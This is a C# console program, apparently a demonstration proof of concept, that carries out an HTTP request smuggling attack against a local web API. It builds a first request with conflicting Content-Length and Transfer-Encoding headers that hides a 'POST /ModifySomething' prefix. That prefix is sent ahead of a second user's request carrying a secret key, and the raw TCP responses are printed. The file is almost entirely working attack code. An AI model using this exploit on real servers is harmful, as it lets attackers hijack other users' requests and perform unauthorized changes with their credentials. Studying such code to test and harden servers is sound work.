// See https://aka.ms/new-console-template for more information

// Just to wait for API to start and be ready for requests
using System.Net.Sockets;
using System.Text;

await Task.Delay(10000);

Console.WriteLine("----- STARTING THE ATTACK -----");

// Create request 1 request
var request1 = new StringBuilder();
request1.AppendLine("GET /GetWeatherForecast HTTP/1.1");
request1.AppendLine("Host: localhost:5269");
request1.AppendLine("Accept: application/json");
request1.AppendLine("Content-Type: application/json");
request1.AppendLine("secret-key: randomUserSecret");
request1.AppendLine("Connection: keep-alive");
request1.AppendLine("Content-Length: 54");
request1.AppendLine("Transfer-Encoding: chunked");
request1.AppendLine();
request1.AppendLine("6");
request1.AppendLine("\"miau\"");
request1.AppendLine("0");
request1.AppendLine();
request1.AppendLine("POST /ModifySomething/resource333 HTTP/1.1");
request1.AppendLine("Foo: x");

// Create request 2 request
var request2 = new StringBuilder();
request2.AppendLine("GET /GetWeatherForecast HTTP/1.1");
request2.AppendLine("Host: localhost:5269");
request2.AppendLine("Accept: application/json");
request2.AppendLine("Content-Type: application/json");
request2.AppendLine("secret-key: targetUserSecret");
request2.AppendLine();
request2.AppendLine();

// Send all requests
var requests = new[]
{
    //CRUCIAL FOR THIS TO WORK: no carriage return or new line symbols after first request
    request1.ToString().TrimEnd('\r', '\n'),
    request2.ToString()
};
await TcpRequestsAsync(requests);

Console.WriteLine("----- ATTACK FINISHED -----");

Console.ReadLine();
return;


static async Task TcpRequestsAsync(string[] requests)
{
    var tcp = new TcpClient("localhost", 5269);
    
    tcp.SendTimeout = 5000;
    tcp.ReceiveTimeout = 5000;

    Stream stream = tcp.GetStream();

    var requestNumber = 1;
    foreach (var request in requests)
    {
        Console.WriteLine($"=== SENDING REQUEST {requestNumber} ===");
        Console.WriteLine(request);

        var requestBytes = Encoding.ASCII.GetBytes(request);
        await stream.WriteAsync(requestBytes);
        await stream.FlushAsync();

        // Read the HTTP response properly
        var response = await ReadHttpResponseAsync(stream);

        Console.WriteLine($"=== RESPONSE {requestNumber} ===");
        Console.WriteLine(response);

        requestNumber++;
    }

    Console.WriteLine("All requests sent. Connection is OPEN. Press ENTER to close...");
    Console.ReadLine();

    // Now explicitly close the connection when user presses ENTER
    stream.Close();
    tcp.Close();
}

static async Task<string> ReadHttpResponseAsync(Stream stream)
{
    var buffer = new byte[8192];
    var responseData = new List<byte>();
    
    // Read headers first
    var headersComplete = false;
    var headerEndIndex = -1;
    
    while (!headersComplete)
    {
        var bytesRead = await stream.ReadAsync(buffer.AsMemory(0, buffer.Length));
        if (bytesRead == 0)
            break;
            
        responseData.AddRange(buffer.Take(bytesRead));
        
        // Check if we have complete headers (\r\n\r\n)
        headerEndIndex = BinaryMatch(responseData.ToArray(), "\r\n\r\n"u8.ToArray());
        if (headerEndIndex >= 0)
        {
            headersComplete = true;
        }
    }
    
    if (headerEndIndex < 0)
        return Encoding.UTF8.GetString(responseData.ToArray());
    
    // Parse headers to get Content-Length
    var headers = Encoding.ASCII.GetString(responseData.ToArray(), 0, headerEndIndex);
    var bodyStartIndex = headerEndIndex + 4;
    
    // Extract Content-Length
    var contentLength = GetContentLength(headers);
    
    if (contentLength > 0)
    {
        // Read remaining body based on Content-Length
        var bodyBytesReceived = responseData.Count - bodyStartIndex;
        var bodyBytesRemaining = contentLength - bodyBytesReceived;
        
        while (bodyBytesRemaining > 0)
        {
            var bytesRead = await stream.ReadAsync(buffer.AsMemory(0, Math.Min(buffer.Length, bodyBytesRemaining)));
            if (bytesRead == 0)
                break;
                
            responseData.AddRange(buffer.Take(bytesRead));
            bodyBytesRemaining -= bytesRead;
        }
    }
    else if (headers.Contains("Transfer-Encoding: chunked", StringComparison.OrdinalIgnoreCase))
    {
        // Read chunked encoding
        await ReadChunkedBodyAsync(stream, responseData, bodyStartIndex);
    }
    
    return Encoding.UTF8.GetString(responseData.ToArray());
}

static int GetContentLength(string headers)
{
    var lines = headers.Split("\r\n");
    foreach (var line in lines)
    {
        if (line.StartsWith("Content-Length:", StringComparison.OrdinalIgnoreCase))
        {
            var value = line.Substring(15).Trim();
            if (int.TryParse(value, out var length))
                return length;
        }
    }
    return -1;
}

static async Task ReadChunkedBodyAsync(Stream stream, List<byte> responseData, int bodyStartIndex)
{
    var buffer = new byte[8192];
    var chunkBuffer = new List<byte>(responseData.Skip(bodyStartIndex).ToArray());
    
    while (true)
    {
        // Read chunk size line
        var chunkSizeEndIndex = BinaryMatch(chunkBuffer.ToArray(), "\r\n"u8.ToArray());
        
        while (chunkSizeEndIndex < 0)
        {
            var bytesRead = await stream.ReadAsync(buffer.AsMemory(0, buffer.Length));
            if (bytesRead == 0)
                return;
                
            chunkBuffer.AddRange(buffer.Take(bytesRead));
            responseData.AddRange(buffer.Take(bytesRead));
            chunkSizeEndIndex = BinaryMatch(chunkBuffer.ToArray(), "\r\n"u8.ToArray());
        }
        
        var chunkSizeLine = Encoding.ASCII.GetString(chunkBuffer.Take(chunkSizeEndIndex).ToArray());
        var chunkSize = Convert.ToInt32(chunkSizeLine.Trim(), 16);
        
        if (chunkSize == 0)
        {
            // Read final \r\n
            var needed = chunkSizeEndIndex + 4 - chunkBuffer.Count;
            while (needed > 0)
            {
                var bytesRead = await stream.ReadAsync(buffer.AsMemory(0, buffer.Length));
                if (bytesRead == 0)
                    break;
                responseData.AddRange(buffer.Take(bytesRead));
                needed -= bytesRead;
            }
            break;
        }
        
        // Read chunk data + \r\n
        var totalNeeded = chunkSizeEndIndex + 2 + chunkSize + 2;
        while (chunkBuffer.Count < totalNeeded)
        {
            var bytesRead = await stream.ReadAsync(buffer.AsMemory(0, buffer.Length));
            if (bytesRead == 0)
                return;
                
            chunkBuffer.AddRange(buffer.Take(bytesRead));
            responseData.AddRange(buffer.Take(bytesRead));
        }
        
        // Remove processed chunk from buffer
        chunkBuffer = chunkBuffer.Skip(totalNeeded).ToList();
    }
}

static int BinaryMatch(byte[] input, byte[] pattern)
{
    var sLen = input.Length - pattern.Length + 1;
    var match = true;
    for (var i = 0; i < sLen; ++i)
    {
        for (var j = 0; j < pattern.Length; ++j)
        {
            if (input[i + j] != pattern[j])
            {
                match = false;
                break;
            }
        }
        if (match)
        {
            return i;
        }
        match = true;
    }
    return -1;
}